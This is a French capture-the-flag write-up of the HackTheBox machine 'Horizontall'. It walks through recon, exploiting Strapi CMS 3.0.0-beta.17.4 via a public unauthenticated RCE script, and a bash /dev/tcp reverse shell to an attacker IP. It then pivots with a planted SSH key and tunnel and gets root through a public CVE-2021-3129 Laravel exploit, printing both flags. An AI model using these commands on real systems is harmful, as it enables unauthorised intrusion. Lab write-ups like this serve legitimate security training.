---
title: "HTB - Horizontall"
date: 2026-12-24 04:00:00 +0100
categories: [HackTheBox, Linux]
tags: [htb, easy, strapi, laravel, nosql-injection, ssh-tunnel]
---

## Infos

| OS    | Difficulté | IP              |
|:------|:-----------|:----------------|
| Linux | Easy       | 10.129.104.194  |
![HTB Horizontall](/assets/img/htb/horizontal/horizontal-cover.png)

## Reconnaissance

```bash
nmap -sC -sV 10.129.104.194
```

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.14.0 (Ubuntu)
|_http-server-header: nginx/1.14.0 (Ubuntu)
|_http-title: Did not follow redirect to http://horizontall.htb
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

![Scan nmap initial](/assets/img/htb/horizontal/nmap.png)

Le serveur redirige vers le nom de domaine `horizontall.htb`, qu'on ajoute à `/etc/hosts` :

```bash
echo "10.129.104.194 horizontall.htb" | sudo tee -a /etc/hosts
```

## Énumération web

Le site est construit en Vue.js. En ouvrant les outils de développement (F12 > Network), on repère le fichier JavaScript principal : `app.c68eb462.js`. En l'inspectant, on trouve dans la méthode `getReviews` du composant `App` un appel vers un sous-domaine caché :

```javascript
r.a.get("http://api-prod.horizontall.htb/reviews")
```

![Sous-domaine caché trouvé dans le JS](/assets/img/htb/horizontal/devtools-js.png)

On ajoute ce second vhost :

```bash
echo "10.129.104.194 api-prod.horizontall.htb" | sudo tee -a /etc/hosts
```

## Énumération de l'API

On énumère les répertoires du vhost `api-prod` :

```bash
gobuster dir -u http://api-prod.horizontall.htb -w ~/SecLists/Discovery/Web-Content/common.txt
```

```text
ADMIN   (Status: 200) [Size: 854]
Admin   (Status: 200) [Size: 854]
admin   (Status: 200) [Size: 854]
```

![Découverte de la page admin](/assets/img/htb/horizontal/gobuster-admin.png)

On regarde les en-têtes de réponse du serveur, et deux endpoints spécifiques :

```bash
curl -I http://api-prod.horizontall.htb
curl http://api-prod.horizontall.htb/admin/init
curl http://api-prod.horizontall.htb/admin/strapiVersion
```

```text
X-Powered-By: Strapi <strapi.io>
{"data":{...,"strapiVersion":"3.0.0-beta.17.4"}}
[{"strapiVersion":"3.0.0-beta.17.4"}]
```

![Identification de Strapi et de sa version](/assets/img/htb/horizontal/strapi-detection.png)

Le serveur est un **Strapi CMS 3.0.0-beta.17.4**.

## Recherche de vulnérabilités

```bash
searchsploit strapi
```

```text
Strapi 3.0.0-beta - Set Password (Unauthenticated)                         | multiple/webapps/50237.py
Strapi 3.0.0-beta.17.7 - Remote Code Execution (RCE) (Authenticated)       | multiple/webapps/50238.py
Strapi CMS 3.0.0-beta.17.4 - Remote Code Execution (RCE) (Unauthenticated) | multiple/webapps/50239.py
Strapi CMS 3.0.0-beta.17.4 - Set Password (Unauthenticated) (Metasploit)   | nodejs/webapps/50716.rb
```

![Recherche d'exploits avec searchsploit](/assets/img/htb/horizontal/searchsploit.png)

L'exploit **50239** correspond exactement à cette version, sans authentification nécessaire. Il combine deux failles :

- une **injection NoSQL** dans la réinitialisation de mot de passe (`/admin/auth/reset-password`), qui permet de définir un nouveau mot de passe admin sans jeton valide ;
- une **injection de commandes** dans l'installation de plugin, exploitée une fois connecté en admin, pour obtenir l'exécution de code sur le serveur.

## Exploitation

```bash
python3 stripa.py http://api-prod.horizontall.htb
```

```text
[+] Checking Strapi CMS Version running
[+] Seems like the exploit will work!!!
[+] Executing exploit

[+] Password reset was successfully
[+] Your email is: admin@horizontall.htb
[+] Your new credentials are: admin:SuperStrongPassword1
[+] Your authenticated JSON Web Token: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...
```

![Exécution de l'exploit Strapi](/assets/img/htb/horizontal/exploit-strapi.png)

Le script propose ensuite d'injecter une commande. On lui fournit un reverse shell :

```bash
bash -c 'bash -i >& /dev/tcp/10.10.15.104/4444 0>&1'
```

```text
[+] Triggering Remote code executin
[*] Rember this is a blind RCE don't expect to see output
```

Comme l'exécution est **aveugle**, on écoute sur la machine d'attaque :

```bash
nc -lvn 4444
```

```text
bash: cannot set terminal process group (1964): Inappropriate ioctl for device
bash: no job control in this shell
strapi@horizontall:~/myapi$
```

![Shell obtenu sous l'utilisateur strapi](/assets/img/htb/horizontal/shell-strapi.png)

## User flag

```bash
find / -name "user.txt" 2>/dev/null
cat /home/developer/user.txt
```

```text
/home/developer/user.txt
1ec86e02836b81189605e588d9a6bc02
```

![Récupération du flag utilisateur](/assets/img/htb/horizontal/user-flag.png)

## Élévation de privilèges — reconnaissance

On regarde les ports en écoute localement :

```bash
ss -tulpn
```

Un service **Laravel** écoute sur `127.0.0.1:8000`, inaccessible depuis l'extérieur.

## Pivot via tunnel SSH

On crée une paire de clés SSH et on l'ajoute au compte `strapi` :

```bash
ssh-keygen -t rsa -f strapi

mkdir -p ~/.ssh
echo "<clé publique strapi.pub>" >> ~/.ssh/authorized_keys
chmod 700 ~/.ssh
chmod 600 ~/.ssh/authorized_keys
```

Depuis la machine d'attaque, on ouvre un tunnel vers le port local de Laravel :

```bash
ssh -N -i strapi -L 8000:127.0.0.1:8000 strapi@horizontall.htb
```

Le port `8000` de la cible est désormais accessible via `127.0.0.1:8000` en local.

## Exploitation de Laravel — CVE-2021-3129

Le service correspond à **CVE-2021-3129**, une exécution de code à distance via le driver de log `Monolog` en mode debug.

```bash
git clone https://github.com/nth347/CVE-2021-3129_exploit.git
cd CVE-2021-3129_exploit
chmod +x exploit.py

./exploit.py http://127.0.0.1:8000 Monolog/RCE1 'id'
```

L'exécution se fait directement avec les droits de **root**.

## Root flag

```bash
id
cat /root/root.txt
```

```text
uid=0(root) gid=0(root) groups=0(root)
30aca9636c34635f8bdc2f6b6ac56fb
```

![Shell root et flag final](/assets/img/htb/horizontal/root-flag.png)

## Ce que j'ai appris

- Le JavaScript minifié d'une SPA (Vue/React) révèle souvent des endpoints ou sous-domaines internes — toujours l'inspecter via Network ou Sources.
- Une version de CMS exposée dans les en-têtes HTTP (`X-Powered-By`) suffit pour cibler un exploit précis avec `searchsploit`.
- Un service qui n'écoute qu'en local (`127.0.0.1`) reste exploitable via un **tunnel SSH**, sans avoir besoin d'accès direct au port.
- Une RCE "aveugle" (sans sortie visible) nécessite de rebondir par un reverse shell pour exploiter réellement l'accès obtenu.
